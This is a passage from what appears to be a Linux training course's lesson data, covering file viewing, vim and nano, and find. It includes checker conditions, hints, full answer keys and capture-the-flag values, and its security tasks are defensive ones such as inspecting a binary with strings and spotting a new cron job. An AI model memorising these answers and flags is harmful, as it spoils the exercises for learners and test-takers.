say ELF, which means a Linux program."],learnHtml:"A program is not text, so <code>cat</code> would fill the screen with nonsense. <code>xxd</code> shows the bytes safely. Add <code>| head</code> to see only the first lines.",answer:{cmds:["xxd configs/updater | head"]},titleHtml:"Look at the first bytes of <code>configs/updater</code> in hex",detailHtml:"<code>xxd</code> or <code>hexdump -C</code>. Pipe it into <code>head</code> so it stops early."},{id:"str",title:"Find the flag inside that program without running it",type:"flag_submitted",flag_id:"flag-1",see:{t:"Binary files",id:"s-binary-files"},near:[{k:"cmd",re:"^(\\.\\/)?(configs\\/)?\\.?\\/?updater",fl:"",html:"Never run an unknown program to see what it does. Use <code>strings configs/updater</code>."}],hints:["You need only the parts that people can read.","There is a command with exactly that name: <code>strings</code>. It does not start the program.","Type <code>strings configs/updater</code> and look near the end for <strong>SHELLSCHOOL{strings_tell_tales}</strong>."],learnHtml:"<code>strings</code> prints only the readable parts of a file. It is often the first thing an analyst does with an unknown program, because nothing gets executed.",answer:{v:"SHELLSCHOOL{strings_tell_tales}"},titleHtml:"Find the flag inside that program without running it"},{id:"tac",title:"Print the end of a file first, using `tac`",type:"simulated_state",condition:"ran(tac)",see:{t:"Pick by size",id:"s-pick-by-size"},near:[{k:"prog",name:"tac"}],hints:["Write &quot;cat&quot; backwards.","It prints the last line first. Any text file will do.","Type <code>tac notes.txt</code>"],learnHtml:"<code>tac</code> is <code>cat</code> backwards: last line first. It is handy when the newest entries are at the bottom.",answer:{cmds:["tac notes.txt"]},titleHtml:"Print the end of a file first, using <code>tac</code>"}],flags:[{id:"flag-1",value:"SHELLSCHOOL{strings_tell_tales}",points:100,awarded_for:"Reading strings in a binary"}],quiz:[{id:"q1",prompt:"A log file is 4 GB. Which command do you open it with?",options:["nano","less","tac","cat"],correct:1,explanation:"`less` reads only what it shows. `cat` would print for minutes.",promptHtml:"A log file is 4 GB. Which command do you open it with?",optionsHtml:["nano","less","tac","cat"],explHtml:"<code>less</code> reads only what it shows. <code>cat</code> would print for minutes."},{id:"q2",prompt:"What does `tail -f` do?",options:["Formats the file","Keeps running and prints new lines as they are written","Deletes the end","Shows the first lines"],correct:1,explanation:"Perfect for watching a log while you test something in another window.",promptHtml:"What does <code>tail -f</code> do?",optionsHtml:["Formats the file","Keeps running and prints new lines as they are written","Deletes the end","Shows the first lines"],explHtml:"Perfect for watching a log while you test something in another window."},{id:"q3",prompt:"Why is `strings` a good first step with an unknown program?",options:["It runs it safely","It decrypts it","It removes viruses","It shows addresses, messages and file names without running it"],correct:3,explanation:"Looking is safe. Running is not.",promptHtml:"Why is <code>strings</code> a good first step with an unknown program?",optionsHtml:["It runs it safely","It decrypts it","It removes viruses","It shows addresses, messages and file names without running it"],explHtml:"Looking is safe. Running is not."}],groups:[{title:"Short and long files",checks:["cat","head","tail","wc"]},{title:"Move around in a log",checks:["less","follow"]},{title:"Compare",checks:["diff"]},{title:"Look inside a program",checks:["hexd","str","tac"]}],walk:`<ol>
<li><code>cat -n notes.txt</code></li>
<li><code>head -n 5 /var/log/auth.log</code></li>
<li><code>tail -n 3 /var/log/auth.log</code></li>
<li><code>wc -l /var/log/syslog</code>: 340</li>
<li><code>less /var/log/syslog</code>, then <code>/ERROR</code> Enter, <code>G</code>, <code>q</code></li>
<li><code>tail -f /var/log/syslog</code>, then Ctrl+C</li>
<li><code>diff configs/sshd-monday.conf configs/sshd-tuesday.conf</code>: PermitRootLogin went from no to yes.</li>
<li><code>xxd configs/updater | head</code></li>
<li><code>strings configs/updater</code></li>
<li><code>tac notes.txt</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>Which command fits which file</li>
<li>How to move around in a pager</li>
<li>How to compare files and look inside programs</li>
</ul>
<h2 id="s-pick-by-size">Pick by size</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Best for</th>
</tr>
</thead>
<tbody><tr>
<td><code>cat</code></td>
<td>Short files. <code>-n</code> numbers the lines, <code>-A</code> shows hidden characters</td>
</tr>
<tr>
<td><code>less</code></td>
<td>Long files. Scroll, search, leave with <code>q</code></td>
</tr>
<tr>
<td><code>more</code></td>
<td>The older, simpler pager</td>
</tr>
<tr>
<td><code>head</code>, <code>tail</code></td>
<td>The first or last lines. <code>-n 20</code> picks how many</td>
</tr>
<tr>
<td><code>tail -f</code></td>
<td>Watching a file grow</td>
</tr>
<tr>
<td><code>wc</code></td>
<td>Counting. <code>-l</code> lines, <code>-w</code> words, <code>-c</code> bytes</td>
</tr>
<tr>
<td><code>nl</code></td>
<td>Numbering lines</td>
</tr>
<tr>
<td><code>tac</code>, <code>rev</code></td>
<td>Last line first, or each line backwards</td>
</tr>
<tr>
<td><code>fold -w 80</code></td>
<td>Breaking long lines</td>
</tr>
</tbody></table></div>
<h2 id="s-inside-less-and-man">Inside <code>less</code> and <code>man</code></h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Key</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td>Space, <code>b</code></td>
<td>Page down, page up</td>
</tr>
<tr>
<td><code>g</code>, <code>G</code></td>
<td>Start, end</td>
</tr>
<tr>
<td><code>/word</code></td>
<td>Search forward. <code>?word</code> searches back</td>
</tr>
<tr>
<td><code>n</code>, <code>N</code></td>
<td>Next and previous match</td>
</tr>
<tr>
<td><code>q</code></td>
<td>Leave</td>
</tr>
</tbody></table></div>
<h2 id="s-comparing">Comparing</h2>
<ul>
<li><code>diff a b</code> prints the lines that differ. <code>&lt;</code> is the first file, <code>&gt;</code> the second. <code>-u</code> gives the style used by Git.</li>
<li><code>cmp a b</code> finds the first byte that differs. Good for binary files.</li>
<li><code>comm a b</code> compares two sorted lists: only in a, only in b, in both.</li>
</ul>
<p>When something broke overnight, compare today&#39;s settings with yesterday&#39;s. It is often one line.</p>
<h2 id="s-binary-files">Binary files</h2>
<p>Do not <code>cat</code> a program. The bytes confuse the terminal. (If that happens, type <code>reset</code>.)</p>
<ul>
<li><code>file x</code> says what it is.</li>
<li><code>strings x</code> prints readable text of four characters or more.</li>
<li><code>xxd x</code> and <code>hexdump -C x</code> show the raw bytes.</li>
</ul>
<h2 id="s-where-logs-live">Where logs live</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>File</th>
<th>Holds</th>
</tr>
</thead>
<tbody><tr>
<td><code>/var/log/auth.log</code></td>
<td>Logins and sudo</td>
</tr>
<tr>
<td><code>/var/log/syslog</code></td>
<td>Almost everything else</td>
</tr>
<tr>
<td><code>/var/log/nginx/</code></td>
<td>Web requests</td>
</tr>
<tr>
<td><code>/var/log/dpkg.log</code></td>
<td>Installed packages</td>
</tr>
</tbody></table></div>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://csrc.nist.gov/pubs/sp/800/92/final" target="_blank" rel="noopener noreferrer">NIST SP 800-92: Guide to Computer Security Log Management</a></li>
</ul>
`,module:"02-linux-101",rabbits:[{id:"uselesscat",title:"The Useless Use of Cat Award",story:"You piped cat into a program that can open files by itself. In the 1990s, Usenet readers handed out an award for this. It works perfectly well, so be proud of your prize.",clue:"Pipe `cat` into something that did not need it.",when:"typed(/^cat \\S+ *\\| *(grep|head|tail|wc|less|sort|nl|tac)\\b/)",link:["The rules of the award","https://en.wikipedia.org/wiki/Cat_(Unix)"],clueHtml:"Pipe <code>cat</code> into something that did not need it."},{id:"lessmore",title:"Less is more",story:"`more` shows a file page by page, but at first it could not go back. So someone wrote a better one and called it `less`. Since then, less does more than more.",clue:"Use the older brother of `less`.",when:"ran(more)",link:["The history of less","https://en.wikipedia.org/wiki/Less_(Unix)"],clueHtml:"Use the older brother of <code>less</code>."}]},{schema_version:1,id:"05-nano-and-vim",title:"Edit files with nano and vim",summary:"One editor you can use right away, and one that is on every server. Learn to leave both.",track:"core",difficulty:"beginner",estimated_minutes:25,tags:["linux","editors","vim","nano"],objectives:["Edit and save with nano","Use the vim modes without panic","Change many lines at once"],standards:{mitre_attack:["T1565.001"]},lesson:"lesson.md",desktop:{machine:"linux",apps:["terminal","files","guide"],open:["terminal"],files:[{path:"/home/learner/shopping.txt",content:`coffee
milk
rope
lantern oil
`},{path:"/home/learner/app.conf",content:`# berth display settings
name=berth-display
listen_port=8080
admin_port=8080
status_port=8080
debug=true
colour=green
`},{path:"/home/learner/letter.txt",content:`Dear harbour master,

DELETE THIS LINE
The lantern on berth 4 is broken.
Please send somebody.

Yours, Mira
`}]},checks:[{id:"n1",title:"Open `shopping.txt` in nano, add a line that says `biscuits`, and save",detail:"Ctrl+O then Enter saves. Ctrl+X leaves.",type:"simulated_state",condition:"nano-saved && has(/home/learner/shopping.txt, /^biscuits$/m)",see:{t:"nano",id:"s-nano"},near:[{k:"if",cond:"has(/home/learner/shopping.txt, /biscuits/)",html:"The word is there, but it needs a line of its own. Open the file again and press Enter before it."},{k:"if",cond:"nano-saved",html:"You saved, but there is no line with just <code>biscuits</code>. Open the file again and check the spelling."}],hints:["Open the file first: <code>nano shopping.txt</code>. Then move the cursor to the end with the arrow keys.","Type <code>biscuits</code> on its own line. The bottom of the screen shows what the keys do. <code>^O</code> means Ctrl+O.","<code>nano shopping.txt</code>, go to the last line, type <code>biscuits</code>, press Ctrl+O and Enter to save, then Ctrl+X to leave."],learnHtml:"<code>nano</code> works like a simple text editor. Just type. The two lines at the bottom show the keys, where <code>^</code> means Ctrl. Start it with <code>nano</code> and a file name.",answer:{steps:["<code>nano shopping.txt</code>, go to the last line, type <code>biscuits</code>, press Ctrl+O and Enter to save, then Ctrl+X to leave."]},titleHtml:"Open <code>shopping.txt</code> in nano, add a line that says <code>biscuits</code>, and save",detailHtml:"Ctrl+O then Enter saves. Ctrl+X leaves."},{id:"n2",title:"In nano, search for a word with Ctrl+W",type:"simulated_state",condition:"nano-search",see:{t:"nano",id:"s-nano"},near:[],hints:["Look at the bottom two lines in nano. Which one says &quot;Where Is&quot;?","It is Ctrl+W. nano then asks what to look for.","Open any file in nano, press Ctrl+W, type <code>milk</code> and press Enter. In a browser on Windows, F6 does the same."],learnHtml:"In a long file, searching is faster than scrolling. In nano that is Ctrl+W, for &quot;where is&quot;.",answer:{steps:["Open any file in nano, press Ctrl+W, type <code>milk</code> and press Enter.","In a browser on Windows, F6 does the same."]},titleHtml:"In nano, search for a word with Ctrl+W"},{id:"v1",title:"Open `letter.txt` in vim and leave again without changing anything",type:"simulated_state",condition:"vim-quit",see:{t:"vim",id:"s-vim"},near:[{k:"if",cond:"vim-insert && !vim-quit",html:"You are typing text now. Press Escape first, then <code>:q!</code> to leave without saving."}],hints:["Open it with <code>vim letter.txt</code>. Do not type anything else yet.","Type a colon. It appears at the bottom of the window. Then type the letter for quit.","<code>:q</code> and Enter. If you see <code>-- INSERT --</code> at the bottom, press Escape first."],learnHtml:"In vim, keys are <strong>commands</strong> until you say you want to type. That surprises everybody once. To leave, type a colon and q, then Enter: <code>:q</code>. If it seems stuck, press Escape first.",answer:{steps:["<code>:q</code> and Enter.","If you see <code>-- INSERT --</code> at the bottom, press Escape first."]},titleHtml:"Open <code>letter.txt</code> in vim and leave again without changing anything"},{id:"v2",title:"In vim, delete the line `DELETE THIS LINE` with `dd`",type:"simulated_state",condition:"vim-dd && !has(/home/learner/letter.txt, /DELETE THIS LINE/) && has(/home/learner/letter.txt, /lantern on berth 4/)",see:{t:"Changing",id:"s-changing"},near:[{k:"if",cond:"vim-dd && vim-force",html:"You left with <code>:q!</code>, which throws changes away. Do it again and leave with <code>:wq</code>."},{k:"if",cond:"vim-dd && !has(/home/learner/letter.txt, /lantern on berth 4/)",html:"One line too many is gone. Open the file and add &quot;The lantern on berth 4 is broken.&quot; again."}],hints:["You have to be in normal mode, where keys are commands. Press Escape if you are not sure.","Move down to the line with the arrow keys or <code>j</code>. Then press <code>d</code> twice, quickly.","<code>vim letter.txt</code>, down to DELETE THIS LINE, <code>dd</code>, then <code>:wq</code> and Enter. If you delete too much, press <code>u</code>."],learnHtml:"Outside of typing mode, <code>dd</code> deletes the whole line under the cursor. Move there with the arrow keys. <code>:wq</code> writes the file and quits.",answer:{steps:["<code>vim letter.txt</code>, down to DELETE THIS LINE, <code>dd</code>, then <code>:wq</code> and Enter.","If you delete too much, press <code>u</code>."]},titleHtml:"In vim, delete the line <code>DELETE THIS LINE</code> with <code>dd</code>"},{id:"v3",title:"Add `P.S. Bring a ladder.` at the end of the letter and save",type:"simulated_state",condition:"vim-insert && has(/home/learner/letter.txt, /ladder/)",see:{t:"Moving",id:"s-moving"},near:[{k:"if",cond:"vim-insert && vim-force",html:"You left with <code>:q!</code>, so the new line was not saved. Use <code>:wq</code> this time."}],hints:["Three steps: go to the end, open a new line, type.","A capital <code>G</code> jumps to the last line. A small <code>o</code> opens a line below and starts typing mode.","<code>vim letter.txt</code>, <code>G</code>, <code>o</code>, type <code>P.S. Bring a ladder.</code>, press Escape, then <code>:wq</code> and Enter."],learnHtml:"<code>G</code> jumps to the last line, and <code>o</code> opens an empty line below it and lets you type. Press Escape when you are done typing.",answer:{steps:["<code>vim letter.txt</code>, <code>G</code>, <code>o</code>, type `P.S.","Bring a ladder.<code>, press Escape, then </code>:wq` and Enter."]},titleHtml:"Add <code>P.S. Bring a ladder.</code> at the end of the letter and save"},{id:"v4",title:"Undo something with `u`, and copy a line with `yy` and `p`",type:"simulated_state",condition:"vim-u && vim-yy && vim-p",see:{t:"Changing",id:"s-changing"},near:[{k:"if",cond:"vim-yy && !vim-p",html:"The line is copied. Press <code>p</code> to paste it."},{k:"if",cond:"vim-p && !vim-u",html:"Pasted. Now press <code>u</code> to take it back."}],hints:["Open any file in vim and stay in normal mode.","&quot;y&quot; stands for yank, which means copy. Pressed twice, it takes the whole line. <code>p</code> pastes it below.","Press <code>yy</code>, then <code>p</code>, then <code>u</code>. The copy appears and disappears again. Leave with <code>:q!</code>."],learnHtml:"<code>u</code> takes back your last change. <code>yy</code> copies a line and <code>p</code> puts it below. You can repeat all of them. Try it in any file, it does not matter which.",answer:{steps:["Press <code>yy</code>, then <code>p</code>, then <code>u</code>.","The copy appears and disappears again.","Leave with <code>:q!</code>."]},titleHtml:"Undo something with <code>u</code>, and copy a line with <code>yy</code> and <code>p</code>"},{id:"v5",title:"Make a mess in any file, then leave without saving",type:"simulated_state",condition:"vim-force",see:{t:"The colon commands",id:"s-the-colon-commands"},near:[],hints:["<code>:q</code> refuses if you changed something. What tells vim that you mean it?","An exclamation mark.","Open a file, press <code>i</code>, type some nonsense, press Escape, then <code>:q!</code> and Enter. The file is as it was."],learnHtml:"Sometimes you change something by accident and just want to get out. Adding <code>!</code> means &quot;yes, I am sure&quot;.",answer:{steps:["Open a file, press <code>i</code>, type some nonsense, press Escape, then <code>:q!</code> and Enter.","The file is as it was."]},titleHtml:"Make a mess in any file, then leave without saving"},{id:"v6",title:"In `app.conf`, change every 8080 to 8443 with one command",type:"simulated_state",condition:"vim-sub && has(/home/learner/app.conf, /listen_port=8443\\nadmin_port=8443\\nstatus_port=8443/)",see:{t:"The colon commands",id:"s-the-colon-commands"},near:[{k:"if",cond:"vim-sub && !has(/home/learner/app.conf, /8443/)",html:"The change is not in the file yet. Did you save it with <code>:wq</code>?"},{k:"if",cond:"vim-sub && has(/home/learner/app.conf, /8080/)",html:"Some lines still say 8080. Did you type the <code>%</code>? It means every line, not just this one."}],hints:["You need the substitute command. It begins with a colon.","Build it from parts: <code>%</code> for the whole file, <code>s</code> for substitute, then old and new between slashes, and <code>g</code> for every match.","<code>vim app.conf</code>, then <code>:%s/8080/8443/g</code> and Enter, then <code>:wq</code> and Enter."],learnHtml:"Replacing one by one is slow and easy to get wrong. <code>:%s/old/new/g</code> means: in the whole file, substitute old with new, everywhere on each line. Finish with <code>:wq</code>.",answer:{steps:["<code>vim app.conf</code>, then <code>:%s/8080/8443/g</code> and Enter, then <code>:wq</code> and Enter."]},titleHtml:"In <code>app.conf</code>, change every 8080 to 8443 with one command"},{id:"v7",title:"Also set `debug` to `false` and save",detail:"Search with `/debug`.",type:"simulated_state",condition:"has(/home/learner/app.conf, /^debug=false$/m)",see:{t:"A safe habit",id:"s-a-safe-habit"},near:[{k:"if",cond:"has(/home/learner/app.conf, /^debug=(?!true$|false$)/m)",html:"Close. The line has to read exactly <code>debug=false</code>."}],hints:["Find the line first, then change one word.","Type <code>/debug</code> and Enter to jump there. Then use substitute without the <code>%</code>.","<code>vim app.conf</code>, <code>/debug</code> Enter, <code>:s/true/false/</code> Enter, <code>:wq</code> Enter."],learnHtml:"You can jump straight to a word by typing <code>/</code> and the word. <code>:s/old/new/</code> without the <code>%</code> changes only the current line.",answer:{steps:["<code>vim app.conf</code>, <code>/debug</code> Enter, <code>:s/true/false/</code> Enter, <code>:wq</code> Enter."]},titleHtml:"Also set <code>debug</code> to <code>false</code> and save",detailHtml:"Search with <code>/debug</code>."}],flags:[],quiz:[{id:"q1",prompt:"You are typing in vim, but letters do strange things. Why?",options:["The file is read-only","Caps lock is off","You are in normal mode where keys are commands","The keyboard is broken"],correct:2,explanation:"Press `i` to get into insert mode.",promptHtml:"You are typing in vim, but letters do strange things. Why?",optionsHtml:["The file is read-only","Caps lock is off","You are in normal mode where keys are commands","The keyboard is broken"],explHtml:"Press <code>i</code> to get into insert mode."},{id:"q2",prompt:"How do you leave vim and throw away your changes?",options:["Ctrl+X",":q!",":wq","Ctrl+C"],correct:1,explanation:"`:q` refuses if there are changes. The `!` means you are sure.",promptHtml:"How do you leave vim and throw away your changes?",optionsHtml:["Ctrl+X",":q!",":wq","Ctrl+C"],explHtml:"<code>:q</code> refuses if there are changes. The <code>!</code> means you are sure."},{id:"q3",prompt:"Why learn vim at all?",options:["It is prettier","It is required by law","It is newer","A simple form of it is on almost every Unix system, even tiny ones"],correct:3,explanation:"On a broken server or a small device it may be the only editor there is.",promptHtml:"Why learn vim at all?",optionsHtml:["It is prettier","It is required by law","It is newer","A simple form of it is on almost every Unix system, even tiny ones"],explHtml:"On a broken server or a small device it may be the only editor there is."}],groups:[{title:"nano, the friendly one",checks:["n1","n2"]},{title:"vim, the one that is everywhere",checks:["v1","v2","v3","v4","v5"]},{title:"Change everything at once",checks:["v6","v7"]}],walk:`<ol>
<li><code>nano shopping.txt</code>. Go to the end, type biscuits. Ctrl+W, type milk, Enter. Ctrl+O, Enter, Ctrl+X.</li>
<li><code>vim letter.txt</code>, then <code>:q</code> Enter.</li>
<li><code>vim letter.txt</code>. Go down two lines, <code>dd</code>. Then <code>G</code>, <code>o</code>, type the P.S., Escape. <code>:wq</code> Enter.</li>
<li><code>vim shopping.txt</code>. <code>yy</code>, <code>p</code>, <code>u</code>, then <code>:q!</code> Enter.</li>
<li><code>vim app.conf</code>. <code>:%s/8080/8443/g</code> Enter. <code>/debug</code> Enter. <code>:s/true/false/</code> Enter. <code>:wq</code> Enter.</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to edit a file on a machine with no desktop</li>
<li>How vim thinks</li>
<li>How to change a setting everywhere at once</li>
</ul>
<h2 id="s-nano">nano</h2>
<p>Type, and it types. The bottom two lines list the keys. <code>^</code> means Ctrl.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Key</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>Ctrl+O</code>, Enter</td>
<td>Save</td>
</tr>
<tr>
<td><code>Ctrl+X</code></td>
<td>Leave</td>
</tr>
<tr>
<td><code>Ctrl+W</code></td>
<td>Search</td>
</tr>
<tr>
<td><code>Ctrl+K</code>, <code>Ctrl+U</code></td>
<td>Cut a line, paste it</td>
</tr>
<tr>
<td><code>Ctrl+C</code></td>
<td>Show where you are</td>
</tr>
</tbody></table></div>
<h2 id="s-vim">vim</h2>
<p><code>vim</code> is the improved version of <code>vi</code>, which is older and even more common. What you learn here works in both.</p>
<p>vim has <strong>modes</strong>. It starts in normal mode, where every key is a command. That feels wrong for a day and fast for the rest of your life.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Mode</th>
<th>Get there with</th>
<th>For</th>
</tr>
</thead>
<tbody><tr>
<td>Normal</td>
<td>Escape</td>
<td>Moving, deleting, copying</td>
</tr>
<tr>
<td>Insert</td>
<td><code>i</code>, <code>a</code>, <code>o</code></td>
<td>Typing</td>
</tr>
<tr>
<td>Command</td>
<td><code>:</code></td>
<td>Saving, leaving, replacing</td>
</tr>
<tr>
<td>Visual</td>
<td><code>v</code>, <code>V</code></td>
<td>Selecting</td>
</tr>
</tbody></table></div>
<h3 id="s-moving">Moving</h3>
<p><code>h j k l</code> or the arrows. <code>w</code> and <code>b</code> jump by word. <code>0</code> and <code>$</code> go to the start and end of the line. <code>gg</code> and <code>G</code> go to the start and end of the file. <code>12G</code> goes to line 12.</p>
<h3 id="s-changing">Changing</h3>
<div class="md-t"><table>
<thead>
<tr>
<th>Keys</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>x</code></td>
<td>Delete a character</td>
</tr>
<tr>
<td><code>dd</code>, <code>3dd</code></td>
<td>Delete a line, or three</td>
</tr>
<tr>
<td><code>yy</code>, <code>p</code></td>
<td>Copy a line, paste it below</td>
</tr>
<tr>
<td><code>u</code>, <code>Ctrl+R</code></td>
<td>Undo, redo</td>
</tr>
<tr>
<td><code>cw</code></td>
<td>Change a word</td>
</tr>
<tr>
<td><code>r</code></td>
<td>Replace one character</td>
</tr>
<tr>
<td><code>.</code></td>
<td>Do the last change again</td>
</tr>
</tbody></table></div>
<h3 id="s-the-colon-commands">The colon commands</h3>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>:w</code></td>
<td>Save</td>
</tr>
<tr>
<td><code>:q</code></td>
<td>Leave</td>
</tr>
<tr>
<td><code>:wq</code> or <code>ZZ</code></td>
<td>Save and leave</td>
</tr>
<tr>
<td><code>:q!</code></td>
<td>Leave and throw changes away</td>
</tr>
<tr>
<td><code>:%s/a/b/g</code></td>
<td>Replace a with b in the whole file</td>
</tr>
<tr>
<td><code>:set number</code></td>
<td>Show line numbers</td>
</tr>
<tr>
<td><code>/word</code>, <code>n</code></td>
<td>Search, next match</td>
</tr>
</tbody></table></div>
<h2 id="s-a-safe-habit">A safe habit</h2>
<p>Copy a settings file before you edit it: <code>cp app.conf app.conf.bak</code>. Then <code>diff</code> shows exactly what you changed.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.vim.org/docs.php" target="_blank" rel="noopener noreferrer">Vim documentation</a></li>
<li><a href="https://www.nano-editor.org/docs.php" target="_blank" rel="noopener noreferrer">GNU nano manual</a></li>
</ul>
`,module:"02-linux-101",rabbits:[{id:"vimexit",title:"You escaped",story:"Millions of people have looked up how to leave vim. You are free. Tell the others.",clue:"Get into vim. Then get out.",when:"vim-quit",link:["Millions of visitors","https://stackoverflow.com/questions/11828270/how-do-i-exit-vim"],clueHtml:"Get into vim. Then get out."},{id:"emacs",title:"Editor wars",story:"People have argued about vi and Emacs since the 1980s. Real programmers, of course, use butterflies.",clue:"Ask for the other editor.",raised:!0,link:["Real programmers","https://xkcd.com/378/"],clueHtml:"Ask for the other editor."},{id:"edstd",title:"The standard text editor",story:"You met ed, from 1969. It was made for printers, not screens, and its favourite error message is a single question mark. An old joke says that a great user will know what is wrong.",clue:"Start the oldest editor of all. Its name has two letters.",when:"tried(/^ed\\b/)",link:["About ed","https://en.wikipedia.org/wiki/Ed_(text_editor)"],clueHtml:"Start the oldest editor of all. Its name has two letters."}]},{schema_version:1,id:"06-find-and-grep",title:"Find anything",summary:"Search a whole server by name, size, age and owner, then search inside files with grep.",track:"core",difficulty:"beginner",estimated_minutes:25,tags:["linux","find","grep","regex"],objectives:["Search by any property of a file","Search text with patterns","Act on every match"],standards:{mitre_attack:["T1083","T1552.001"]},lesson:"lesson.md",desktop:{machine:"linux",apps:["terminal","files","guide"],open:["terminal"],files:[{path:"/var/cache/depot/north/old/lost-manifest.txt",owner:"root",content:`Container HLXU884120, berth 2. Found behind the vending machine.
`,age:30},{path:"/srv/share/draft-budget.txt",owner:"marcus",group:"analysts",content:`do not share yet
`,age:6},{path:"/etc/cron.d/night-job",owner:"root",content:`15 3 * * * root /usr/local/bin/night-job.sh
`,age:.3},{path:"/home/learner/scratch/one.tmp",content:`1
`},{path:"/home/learner/scratch/two.tmp",content:`2
`},{path:"/home/learner/scratch/deep/three.tmp",content:`3
`},{path:"/home/learner/scratch/keep.txt",content:`keep me
`},{path:"/opt/harbour-sync/doc/old/CHANGES",owner:"root",content:`2.6 faster retries
2.5 fixed depot names
build tag SHELLSCHOOL{grep_finds_it_all}
2.4 first public version
`,age:200}]},checks:[{id:"name",title:"Somewhere on this computer is `lost-manifest.txt`. Which folder is it in?",detail:"`find / -name ...` looks everywhere. Add `2>/dev/null` to hide the permission errors.",type:"answer_submitted",prompt:"Full path of the folder",accept:["/var/cache/depot/north/old","/var/cache/depot/north/old/","/var/cache/depot/north/old/lost-manifest.txt"],see:{t:"find",id:"s-find"},near:[{k:"cmd",re:"^find lost",fl:"",html:"Say where to look first: <code>find / -name lost-manifest.txt</code>."},{k:"cmd",re:"^find \\. ",fl:"",html:"That searches only the folder you are in. Start from the top with <code>/</code>."},{k:"prog",name:"find"}],hints:["You know the name, but not the place. So search from the very top.","<code>find</code>, then where to start, then <code>-name</code> and the name. Many folders are closed to you, so add <code>2&gt;/dev/null</code> to hide those errors.","<code>find / -name lost-manifest.txt 2&gt;/dev/null</code> finds it in <strong>/var/cache/depot/north/old</strong>."],learnHtml:"<code>find</code> walks through a folder and everything below it. Say where to look, then what to look for: <code>find /home -name notes.txt</code>. Folders you may not open cause errors, and <code>2&gt;/dev/null</code> hides those.",answer:{v:"/var/cache/depot/north/old"},titleHtml:"Somewhere on this computer is <code>lost-manifest.txt</code>. Which folder is it in?",detailHtml:"<code>find / -name ...</code> looks everywhere. Add <code>2&gt;/dev/null</code> to hide the permission errors."},{id:"conf",title:"How many files under `/etc` end in `.conf`?",type:"answer_submitted",prompt:"Files",accept:["3","three"],see:{t:"find",id:"s-find"},near:[{k:"cmd",re:"^find .*-name \\*",fl:"",html:"Put quotes around the pattern, or the shell may change it first."},{k:"cmd",re:"^ls \\/etc\\/\\*\\.conf",fl:"",html:"That looks only at the first level. <code>find</code> also looks inside the folders below."}],hints:["Search in /etc for every name that ends in .conf, then count the lines.","The pattern is <code>&#39;*.conf&#39;</code>, with quotes. Send the result to <code>wc -l</code>.","<code>find /etc -name &#39;*.conf&#39; 2&gt;/dev/null | wc -l</code> prints <strong>3</strong>."],learnHtml:"Patterns work here too, but put them in quotes: <code>&#39;*.conf&#39;</code>. Otherwise the shell replaces the star before <code>find</code> sees it. <code>| wc -l</code> counts the lines.",answer:{v:"3"},titleHtml:"How many files under <code>/etc</code> end in <code>.conf</code>?"},{id:"size",title:"Which file under `/var/log` is larger than 100 KB?",detail:"`-size +100k`",type:"answer_submitted",prompt:"File name",accept:["access.log","/var/log/nginx/access.log"],see:{t:"find",id:"s-find"},near:[{k:"ans",v:"auth.log",html:"That one is about 85 KB, just under the limit."}],hints:["<code>find</code> can compare sizes. The plus sign means &quot;more than&quot;.","<code>-size +100k</code> means larger than 100 KB. Start in /var/log.","<code>find /var/log -size +100k</code> shows /var/log/nginx/<strong>access.log</strong>."],learnHtml:"<code>-size +10k</code> means larger than 10 KB, and <code>-size -10k</code> means smaller. This is how you find what is filling a disk.",answer:{v:"access.log"},titleHtml:"Which file under <code>/var/log</code> is larger than 100 KB?",detailHtml:"<code>-size +100k</code>"},{id:"new",title:"Something in `/etc` changed in the last day. What?",detail:"`-mtime -1` means less than one day ago. Attackers love this folder.",type:"answer_submitted",prompt:"File name",accept:["night-job","/etc/cron.d/night-job"],wrong:"Add -type f so you only see files.",see:{t:"find",id:"s-find"},near:[{k:"cmd",re:"^find \\/etc -mtime 1",fl:"",html:"Without the minus it means exactly one day ago. Use <code>-mtime -1</code>."},{k:"ans",v:"cron.d",html:"That is the folder. Which file in it is new?"}],hints:["<code>find</code> can also compare dates. The option is <code>-mtime</code>, and it counts days.","<code>-1</code> means less than one day ago. Add <code>-type f</code>, so you see only files.","<code>find /etc -type f -mtime -1 2&gt;/dev/null</code> shows /etc/cron.d/<strong>night-job</strong>. A new scheduled job that nobody mentioned is worth a question."],learnHtml:"When something breaks, ask what changed. <code>-mtime -7</code> finds what changed in the last week. Add <code>-type f</code> to see only files.",answer:{v:"night-job"},titleHtml:"Something in <code>/etc</code> changed in the last day. What?",detailHtml:"<code>-mtime -1</code> means less than one day ago. Attackers love this folder."},{id:"own",title:"Which file in `/srv/share` belongs to marcus?",detail:"`-user`",type:"answer_submitted",prompt:"File name",accept:["draft-budget.txt","/srv/share/draft-budget.txt"],see:{t:"find",id:"s-find"},near:[],hints:["Every file has an owner, and <code>find</code> can search for it.","The option is <code>-user</code>, followed by the name.","<code>find /srv/share -user marcus</code> shows <strong>draft-budget.txt</strong>."],learnHtml:"Every file has an owner. After somebody leaves, or an account is hacked, this shows you everything that account left behind.",answer:{v:"draft-budget.txt"},titleHtml:"Which file in <code>/srv/share</code> belongs to marcus?",detailHtml:"<code>-user</code>"},{id:"exec",title:"Delete every `.tmp` file under `scratch`, and nothing else, with one `find` command",type:"simulated_state",condition:"typed(/^find .*(-delete|-exec)/) && gone(/home/learner/scratch/one.tmp) && gone(/home/learner/scratch/two.tmp) && gone(/home/learner/scratch/deep/three.tmp) && exists(/home/learner/scratch/keep.txt)",see:{t:"find",id:"s-find"},near:[{k:"cmd",re:"^find scratch -name '?\\*\\.tmp'?$",fl:"",html:"That is the right list. Now add <code>-delete</code> at the end."},{k:"cmd",re:"^find scratch -delete",fl:"",html:"Careful: that matches everything, also keep.txt. Always 